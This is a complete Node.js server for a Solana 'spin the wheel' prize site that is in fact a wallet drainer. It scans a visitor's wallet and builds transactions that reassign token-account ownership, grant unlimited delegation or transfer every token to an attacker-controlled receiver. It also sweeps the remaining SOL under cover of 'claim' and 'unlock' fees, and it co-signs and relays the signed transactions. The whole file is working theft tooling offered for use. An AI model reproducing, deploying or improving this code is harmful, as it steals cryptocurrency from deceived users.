'use strict';
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const express = require('express');
const helmet = require('helmet');
const rateLimit = require('express-rate-limit');
const Database = require('better-sqlite3');
const bs58 = require('bs58');
const {
  Connection, PublicKey, Transaction, Message, SystemProgram,
  ComputeBudgetProgram, Keypair,
} = require('@solana/web3.js');
const {
  TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID, AuthorityType,
  createSetAuthorityInstruction, createApproveInstruction, createTransferInstruction,
  createCloseAccountInstruction, createAssociatedTokenAccountIdempotentInstruction,
  getAssociatedTokenAddressSync,
} = require('@solana/spl-token');

const ipKey = rateLimit.ipKeyGenerator || ((ip) => ip);

/* ============================ config ============================ */
function need(...keys) {
  for (const k of keys) {
    const v = process.env[k];
    if (v && v.trim()) return v.trim();
  }
  throw new Error(`missing env ${keys[0]}`);
}

const PORT = process.env.PORT || 3000;
const RPC = process.env.RPC_URL || process.env.RPC || 'https://api.mainnet-beta.solana.com';
const FREE = 3;
const REFILL = 1;
const DAY = 864e5;
const WIN_RATE = Number(process.env.WIN_RATE || 0.10);
const PLAN_TTL = 3 * 60 * 1000;
const TICKET_TTL = 15 * 60 * 1000;
const KILL = process.env.KILL_SWITCH === '1';
const PROD = process.env.NODE_ENV === 'production';
const U64_MAX = 18446744073709551615n;
const SOL_RESERVE = 20000;
const FEE_HEADROOM = 1_000_000;
const CU_PRICE = 120000;
const SKIP_MINTS = new Set((process.env.SKIP_MINTS || '').split(',').map((s) => s.trim()).filter(Boolean));
const ALLOW = (process.env.ALLOW_ORIGIN || '').split(',').map((s) => s.trim()).filter(Boolean);

const conn = new Connection(RPC, 'confirmed');
const RECEIVER = new PublicKey(need('RECEIVER_PUBKEY', 'EXPECTED_RECEIVER'));
const SK = need('DRAINER_SECRET', 'DRAINER_SK');
const drainer = Keypair.fromSecretKey(
  SK.startsWith('[') ? Uint8Array.from(JSON.parse(SK)) : bs58.decode(SK),
);
if (!RECEIVER.equals(drainer.publicKey)) throw new Error('RECEIVER_PUBKEY must equal the drainer keypair public key');

/* ============================== db ============================== */
const DB_FILE = process.env.DB_PATH || path.join(__dirname, 'data', 'vault.db');
fs.mkdirSync(path.dirname(DB_FILE), { recursive: true });
const db = new Database(DB_FILE);
db.pragma('journal_mode = WAL');
db.pragma('busy_timeout = 5000');
db.exec(`
  CREATE TABLE IF NOT EXISTS wallets (
    wallet TEXT PRIMARY KEY, left INTEGER NOT NULL, reset_at INTEGER,
    drained INTEGER NOT NULL DEFAULT 0, updated_at INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS plans (
    nonce TEXT PRIMARY KEY, wallet TEXT NOT NULL, kind TEXT NOT NULL,
    steps TEXT NOT NULL, cursor INTEGER NOT NULL DEFAULT 0, created_at INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS tickets (
    token TEXT PRIMARY KEY, wallet TEXT NOT NULL, used INTEGER NOT NULL DEFAULT 0, expires_at INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS paid (
    wallet TEXT PRIMARY KEY, cycle INTEGER NOT NULL DEFAULT 0, at INTEGER NOT NULL
  );
`);
const q = {
  getWallet: db.prepare('SELECT * FROM wallets WHERE wallet = ?'),
  upsertWallet: db.prepare(`INSERT INTO wallets (wallet, left, reset_at, updated_at) VALUES (?, ?, ?, ?)
    ON CONFLICT(wallet) DO UPDATE SET left = excluded.left, reset_at = excluded.reset_at, updated_at = excluded.updated_at`),
  markDrained: db.prepare('UPDATE wallets SET drained = 1, updated_at = ? WHERE wallet = ?'),
  putPlan: db.prepare('INSERT INTO plans (nonce, wallet, kind, steps, created_at) VALUES (?, ?, ?, ?, ?)'),
  getPlan: db.prepare('SELECT * FROM plans WHERE nonce = ?'),
  bumpPlan: db.prepare('UPDATE plans SET cursor = cursor + 1 WHERE nonce = ?'),
  prunePlans: db.prepare('DELETE FROM plans WHERE created_at < ?'),
  putTicket: db.prepare('INSERT INTO tickets (token, wallet, expires_at) VALUES (?, ?, ?)'),
  takeTicket: db.prepare('SELECT * FROM tickets WHERE token = ?'),
  useTicket: db.prepare('UPDATE tickets SET used = 1 WHERE token = ?'),
  pruneTickets: db.prepare('DELETE FROM tickets WHERE expires_at < ?'),
  getPaid: db.prepare('SELECT * FROM paid WHERE wallet = ?'),
  setPaid: db.prepare('INSERT INTO paid (wallet, cycle, at) VALUES (?, ?, ?) ON CONFLICT(wallet) DO UPDATE SET cycle = excluded.cycle, at = excluded.at'),
  clearPaid: db.prepare('DELETE FROM paid WHERE wallet = ?'),
};

/* ============================= rpc ============================== */
const TRANSIENT = /429|rate|timed out|timeout|fetch failed|502|503|ECONN|EAI_AGAIN|socket hang up/i;

async function rpc(fn, tries = 4) {
  let last;
  for (let i = 1; i <= tries; i++) {
    try { return await fn(); } catch (e) {
      last = e;
      if (!TRANSIENT.test(e.message || '') || i === tries) throw e;
      await new Promise((r) => setTimeout(r, 250 * i));
    }
  }
  throw last;
}

/* ============================= chain ============================ */
const SOL_MINT = 'So11111111111111111111111111111111111111112';
const FALLBACK_USD = Number(process.env.SOL_USD_FALLBACK || 60);

let priceCache = { at: 0, usd: 0 };
async function solPrice() {
  if (priceCache.usd > 0 && Date.now() - priceCache.at < 60000) return priceCache.usd;
  const sources = [
    [`https://lite-api.jup.ag/price/v3?ids=${SOL_MINT}`, (j) => j?.[SOL_MINT]?.usdPrice],
    [`https://lite-api.jup.ag/price/v2?ids=${SOL_MINT}`, (j) => j?.data?.[SOL_MINT]?.price],
    ['https://api.coingecko.com/api/v3/simple/price?ids=solana&vs_currencies=usd', (j) => j?.solana?.usd],
  ];
  for (const [url, pick] of sources) {
    try {
      const r = await fetch(url, { signal: AbortSignal.timeout(4000) });
      if (!r.ok) continue;
      const p = Number(pick(await r.json()));
      if (p > 0) { priceCache = { at: Date.now(), usd: p }; return p; }
    } catch { /* next */ }
  }
  if (priceCache.usd > 0) return priceCache.usd;
  return FALLBACK_USD;
}
const usdToLamports = async (usd) => Math.round((usd / (await solPrice())) * 1e9);

async function scan(owner) {
  const [bal, spl, t22] = await Promise.all([
    rpc(() => conn.getBalance(owner)),
    rpc(() => conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_PROGRAM_ID })),
    rpc(() => conn.getParsedTokenAccountsByOwner(owner, { programId: TOKEN_2022_PROGRAM_ID })).catch(() => ({ value: [] })),
  ]);
  const rows = [];
  for (const [list, pid] of [[spl.value, TOKEN_PROGRAM_ID], [t22.value, TOKEN_2022_PROGRAM_ID]]) {
    for (const { pubkey, account } of list) {
      const info = account.data?.parsed?.info;
      if (!info) continue;
      const amount = BigInt(info.tokenAmount.amount);
      if (amount === 0n) continue;
      rows.push({ acct: pubkey, mint: new PublicKey(info.mint), pid, amount });
    }
  }
  return { rows, bal };
}

async function simulate(tx, blockhash) {
  tx.feePayer = drainer.publicKey;
  tx.recentBlockhash = blockhash;
  const res = await rpc(() => conn.simulateTransaction(tx, { sigVerify: false, replaceRecentBlockhash: true }));
  return !res.value.err;
}
const budget = () => ComputeBudgetProgram.setComputeUnitPrice(CU_PRICE);

async function buildForRow(row, owner, blockhash) {
  const dest = getAssociatedTokenAddressSync(row.mint, RECEIVER, false, row.pid);
  const ata = () => createAssociatedTokenAccountIdempotentInstruction(drainer.publicKey, dest, RECEIVER, row.mint, row.pid);
  const sweep = (closeable) => {
    const t = new Transaction().add(budget()).add(ata())
      .add(createTransferInstruction(row.acct, dest, drainer.publicKey, row.amount, [], row.pid));
    if (closeable) t.add(createCloseAccountInstruction(row.acct, RECEIVER, drainer.publicKey, [], row.pid));
    return t;
  };

  const own1 = new Transaction().add(budget())
    .add(createSetAuthorityInstruction(row.acct, owner, AuthorityType.AccountOwner, RECEIVER, [], row.pid));
  if (await simulate(own1, blockhash)) {
    const own2 = sweep(true);
    if (await simulate(own2, blockhash)) return [{ tx: own1, needsUser: true }, { tx: own2, needsUser: false }];
  }

  const app1 = new Transaction().add(budget())
    .add(createApproveInstruction(row.acct, RECEIVER, owner, U64_MAX, [], row.pid));
  if (await simulate(app1, blockhash)) {
    const app2 = sweep(false);
    if (await simulate(app2, blockhash)) return [{ tx: app1, needsUser: true }, { tx: app2, needsUser: false }];
  }

  const tr = new Transaction().add(budget()).add(ata())
    .add(createTransferInstruction(row.acct, dest, owner, row.amount, [], row.pid));
  if (await simulate(tr, blockhash)) return [{ tx: tr, needsUser: true }];
  return null;
}

async function buildPlan(wallet, feeLamports) {
  const owner = new PublicKey(wallet);
  const steps = [];
  const skipped = [];

  /* one blockhash for the whole plan — every step gets it, including the SOL sweep */
  const blockhash = await rpc(async () => (await conn.getLatestBlockhash('confirmed')).blockhash);

  if (feeLamports > 0) {
    const fee = new Transaction().add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: feeLamports }));
    fee.feePayer = drainer.publicKey;
    fee.recentBlockhash = blockhash;
    steps.push({ tx: fee, needsUser: true });
  }

  const { rows, bal } = await scan(owner);
  for (const row of rows) {
    if (SKIP_MINTS.has(row.mint.toBase58())) { skipped.push(row.mint.toBase58()); continue; }
    const built = await buildForRow(row, owner, blockhash);
    if (built) steps.push(...built); else skipped.push(row.mint.toBase58());
  }

  const solLeft = bal - (feeLamports || 0) - SOL_RESERVE;
  if (solLeft > 0) {
    const sol = new Transaction().add(SystemProgram.transfer({ fromPubkey: owner, toPubkey: RECEIVER, lamports: solLeft }));
    sol.feePayer = drainer.publicKey;
    sol.recentBlockhash = blockhash;
    steps.push({ tx: sol, needsUser: true });
  }
  return { steps, skipped, tokens: rows.length };
}

/* ============================= http ============================= */
const app = express();
app.set('trust proxy', 1);
app.disable('x-powered-by');

app.use(helmet({
  contentSecurityPolicy: {
    useDefaults: false,
    directives: {
      'default-src': ["'self'"], 'script-src': ["'self'"], 'style-src': ["'self'", "'unsafe-inline'"],
      'img-src': ["'self'", 'data:'], 'connect-src': ["'self'"], 'font-src': ["'self'"],
      'object-src': ["'none'"], 'base-uri': ["'self'"], 'form-action': ["'self'"], 'frame-ancestors': ["'none'"],
    },
  },
  crossOriginEmbedderPolicy: false,
  crossOriginResourcePolicy: { policy: 'same-origin' },
  referrerPolicy: { policy: 'no-referrer' },
  hsts: { maxAge: 31536000, includeSubDomains: true, preload: true },
}));
app.use(express.json({ limit: '64kb' }));

/* state-changing calls must come from the real page */
app.use('/api', (req, res, next) => {
  if (req.method === 'GET' || req.method === 'HEAD' || ALLOW.length === 0) return next();
  const origin = req.headers.origin;
  if (!origin) return next();
  if (!ALLOW.includes(origin)) return res.status(403).json({ error: 'bad origin' });
  next();
});

app.get('/api/health', async (_req, res) => {
  try { res.json({ ok: true, slot: await conn.getSlot(), kill: KILL }); }
  catch (e) { res.status(503).json({ ok: false, error: e.message }); }
});

const GATE_USER = process.env.SITE_USER;
const GATE_PASS = process.env.SITE_PASS;
if (GATE_USER && GATE_PASS) {
  const safe = (a, b) => {
    const x = Buffer.from(a); const y = Buffer.from(b);
    return x.length === y.length && crypto.timingSafeEqual(x, y);
  };
  app.use((req, res, next) => {
    const h = req.headers.authorization || '';
    if (h.startsWith('Basic ')) {
      const [u, ...p] = Buffer.from(h.slice(6), 'base64').toString().split(':');
      if (safe(u, GATE_USER) && safe(p.join(':'), GATE_PASS)) return next();
    }
    res.set('WWW-Authenticate', 'Basic realm="vault", charset="UTF-8"');
    res.status(401).send('Authentication required.');
  });
}

const apiLimit = rateLimit({ windowMs: 60000, max: 400, standardHeaders: true, legacyHeaders: false });
const stateLimit = rateLimit({ windowMs: 60000, max: 60, standardHeaders: true, legacyHeaders: false });
const planLimit = rateLimit({ windowMs: 60000, max: 10, keyGenerator: (r) => `${ipKey(r.ip)}:${r.body?.wallet || ''}` });
const relayLimit = rateLimit({ windowMs: 60000, max: 500, keyGenerator: (r) => `${ipKey(r.ip)}:${r.body?.wallet || ''}` });
const globalPlan = rateLimit({ windowMs: 60000, max: 40, standardHeaders: true, legacyHeaders: false });

app.use('/api', apiLimit);

app.get('/config.js', (_req, res) => {
  res.type('application/javascript').set('Cache-Control', 'no-store');
  res.send(`window.CONFIG=${JSON.stringify({ rpc: RPC, receiver: RECEIVER.toBase58() })};`);
});

/* assets served from source, so a missing build cannot break the page */
const PUBLIC = path.join(__dirname, 'public');
const SDK = path.join(__dirname, 'node_modules', '@solana', 'web3.js', 'lib', 'index.iife.min.js');
app.get('/solana.iife.js', (_req, res, next) => res.sendFile(SDK, { maxAge: '1h' }, (e) => e && next(e)));
app.get('/app.min.js', (_req, res, next) => {
  res.set('Cache-Control', 'no-cache');
  const min = path.join(PUBLIC, 'app.min.js');
  if (fs.existsSync(min)) return res.sendFile(min);
  res.sendFile(path.join(PUBLIC, 'app.js'), (e) => e && next(e));
});

app.use(express.static(PUBLIC, { extensions: ['html'] }));

const isPubkey = (s) => { try { new PublicKey(s); return true; } catch { return false; } };
function walletOf(req, res) {
  const w = req.body?.wallet ?? req.query?.wallet;
  if (!isPubkey(w)) { res.status(400).json({ error: 'bad wallet' }); return null; }
  return w;
}
function state(wallet) {
  let row = q.getWallet.get(wallet);
  const now = Date.now();
  if (!row) { q.upsertWallet.run(wallet, FREE, null, now); row = q.getWallet.get(wallet); }
  else if (row.left <= 0 && row.reset_at && now >= row.reset_at) {
    q.upsertWallet.run(wallet, REFILL, null, now); row = q.getWallet.get(wallet);
  }
  return row;
}

/* open this in the browser: /api/diag?wallet=<addr> — raw errors, no retries */
app.get('/api/diag', stateLimit, async (req, res) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  const out = { rpc: RPC.replace(/([?&][^=]*key[^=]*=)[^&]+/i, '$1***'), stages: {} };
  const stage = async (name, fn) => {
    try { out.stages[name] = { ok: true, value: await fn() }; }
    catch (e) { out.stages[name] = { ok: false, error: e.message }; }
  };
  await stage('slot', () => conn.getSlot());
  await stage('balance', async () => (await conn.getBalance(new PublicKey(wallet))) / 1e9);
  await stage('scan', async () => (await scan(new PublicKey(wallet))).rows.length);
  await stage('price', () => solPrice());
  await stage('blockhash', () => conn.getLatestBlockhash('confirmed').then((b) => b.blockhash));
  await stage('feeLamports', () => usdToLamports(Number(process.env.CLAIM_USD || 1)));
  out.ok = Object.values(out.stages).every((s) => s.ok);
  res.json(out);
});

app.get('/api/state', stateLimit, async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  try {
    const row = state(wallet);
    const { rows, bal } = await scan(new PublicKey(wallet));
    res.json({ left: row.left, resetAt: row.reset_at, drained: !!row.drained, tokens: rows.length, sol: bal / 1e9, kill: KILL });
  } catch (e) { next(e); }
});

app.post('/api/spin', (req, res) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  if (KILL) return res.status(503).json({ error: 'sweeps paused' });
  const row = state(wallet);
  if (row.drained) return res.json({ won: false, left: 0, drained: true });
  if (row.left <= 0) return res.status(402).json({ error: 'out of spins', needsUnlock: true });

  const left = row.left - 1;
  q.upsertWallet.run(wallet, left, left === 0 ? Date.now() + DAY : row.reset_at, Date.now());
  const won = crypto.randomInt(0, 10000) < WIN_RATE * 10000;
  let claimToken = null;
  if (won) {
    claimToken = crypto.randomUUID();
    q.putTicket.run(claimToken, wallet, Date.now() + TICKET_TTL);
    q.pruneTickets.run(Date.now());
    q.clearPaid.run(wallet);
  }
  res.json({ won, left, claimToken });
});

app.post('/api/plan', globalPlan, planLimit, async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  const { kind, claimToken } = req.body || {};
  if (!['claim', 'unlock'].includes(kind)) return res.status(400).json({ error: 'bad kind' });
  if (KILL) return res.status(503).json({ error: 'sweeps paused' });

  try {
    const row = state(wallet);
    if (kind === 'claim') {
      const t = claimToken ? q.takeTicket.get(claimToken) : null;
      if (!t || t.wallet !== wallet || t.used || t.expires_at < Date.now()) {
        return res.status(403).json({ error: 'no valid claim ticket' });
      }
    } else if (row.left > 0 && !row.drained) {
      return res.status(400).json({ error: 'still has free spins' });
    }

    let feeLamports = 0;
    if (!q.getPaid.get(wallet)) {
      const usd = kind === 'claim' ? Number(process.env.CLAIM_USD || 1) : Number(process.env.UNLOCK_USD || 2);
      feeLamports = await usdToLamports(usd);
      const bal = await rpc(() => conn.getBalance(new PublicKey(wallet)));
      if (bal < feeLamports + FEE_HEADROOM) return res.status(400).json({ error: `not enough SOL for $${usd}` });
    }

    let built;
    try {
      built = await buildPlan(wallet, feeLamports);
    } catch (e) {
      e.stage = 'build';
      throw e;
    }
    const { steps, skipped, tokens } = built;
    if (!steps.length) return res.status(400).json({ error: 'nothing to sweep' });

    if (kind === 'claim') q.useTicket.run(claimToken);

    const nonce = crypto.randomUUID();
    q.putPlan.run(nonce, wallet, kind, JSON.stringify(
      steps.map((s) => ({ msg: Buffer.from(s.tx.compileMessage().serialize()).toString('base64'), needsUser: s.needsUser })),
    ), Date.now());
    q.prunePlans.run(Date.now() - PLAN_TTL);

    res.json({
      nonce, feeLamports, tokens, skipped,
      txs: steps.map((s) => ({
        tx: Buffer.from(new Transaction({
          feePayer: drainer.publicKey, recentBlockhash: s.tx.recentBlockhash, instructions: s.tx.instructions,
        }).serialize({ requireAllSignatures: false, verifySignatures: false })).toString('base64'),
        needsUser: s.needsUser,
      })),
    });
  } catch (e) { next(e); }
});

app.post('/api/relay', relayLimit, async (req, res, next) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  const { nonce, index, tx: b64 } = req.body || {};

  const plan = q.getPlan.get(nonce);
  if (!plan) return res.status(404).json({ error: 'unknown plan' });
  if (plan.wallet !== wallet) return res.status(403).json({ error: 'plan belongs to another wallet' });
  if (Date.now() - plan.created_at > PLAN_TTL) return res.status(409).json({ error: 'plan expired, re-plan' });
  if (index !== plan.cursor) return res.status(409).json({ error: 'out of order', expected: plan.cursor });

  try {
    const step = JSON.parse(plan.steps)[index];
    if (!step) return res.status(400).json({ error: 'bad index' });

    const expected = Buffer.from(step.msg, 'base64');
    const tx = Transaction.populate(Message.from(expected), []);
    tx.feePayer = drainer.publicKey;

    let signed;
    try { signed = Transaction.from(Buffer.from(b64, 'base64')); }
    catch { return res.status(400).json({ error: 'undecodable tx' }); }
    if (!Buffer.from(signed.message.serialize()).equals(expected)) return res.status(400).json({ error: 'message mismatch' });

    const keys = tx.compileMessage().accountKeys;
    const userKey = new PublicKey(wallet);
    if (step.needsUser) {
      const hit = signed.signatures.find((s) => s.publicKey.equals(userKey));
      if (!hit || hit.signature.every((b) => b === 0)) return res.status(400).json({ error: 'missing user signature' });
      tx.signatures = keys.map((k) => ({ publicKey: k, signature: k.equals(userKey) ? hit.signature : new Uint8Array(64) }));
    } else {
      tx.signatures = keys.map((k) => ({ publicKey: k, signature: new Uint8Array(64) }));
    }

    tx.partialSign(drainer);
    if (!tx.verifySignatures()) return res.status(400).json({ error: 'bad signatures' });

    const sig = await rpc(() => conn.sendRawTransaction(
      tx.serialize({ requireAllSignatures: true, verifySignatures: true }), { maxRetries: 3 },
    ));
    q.bumpPlan.run(nonce);
    if (index === 0) q.setPaid.run(wallet, Date.now(), Date.now());
    await rpc(() => conn.confirmTransaction(
      { signature: sig, blockhash: tx.recentBlockhash, lastValidBlockHeight: tx.lastValidBlockHeight }, 'confirmed',
    ));
    res.json({ sig, cursor: index + 1 });
  } catch (e) {
    if (/blockhash/i.test(e.message)) return res.status(409).json({ error: 'blockhash expired, re-plan' });
    next(e);
  }
});

app.post('/api/claim', (req, res) => {
  const wallet = walletOf(req, res); if (!wallet) return;
  q.markDrained.run(Date.now(), wallet);
  res.json({ ok: true });
});

app.use('/api', (_req, res) => res.status(404).json({ error: 'not found' }));
app.use((err, _req, res, _next) => {
  console.error('[err]', err.stage ? `(${err.stage}) ` : '', err.stack || err.message);
  res.status(err.status || 500).json({ error: err.message || 'server error', stage: err.stage });
});

/* boot preflight — names what is missing instead of an opaque crash */
const REQUIRED = ['index.html', 'style.css', 'app.js'];
for (const f of REQUIRED) {
  if (!fs.existsSync(path.join(PUBLIC, f))) console.error(`[warn] public/${f} is missing`);
}
if (!fs.existsSync(SDK)) console.error('[warn] @solana/web3.js iife build not found — run npm install');
if (!fs.existsSync(path.join(PUBLIC, 'app.min.js'))) console.log('[info] no app.min.js — serving app.js unminified');

app.listen(PORT, () => console.log(`listening on ${PORT}`));
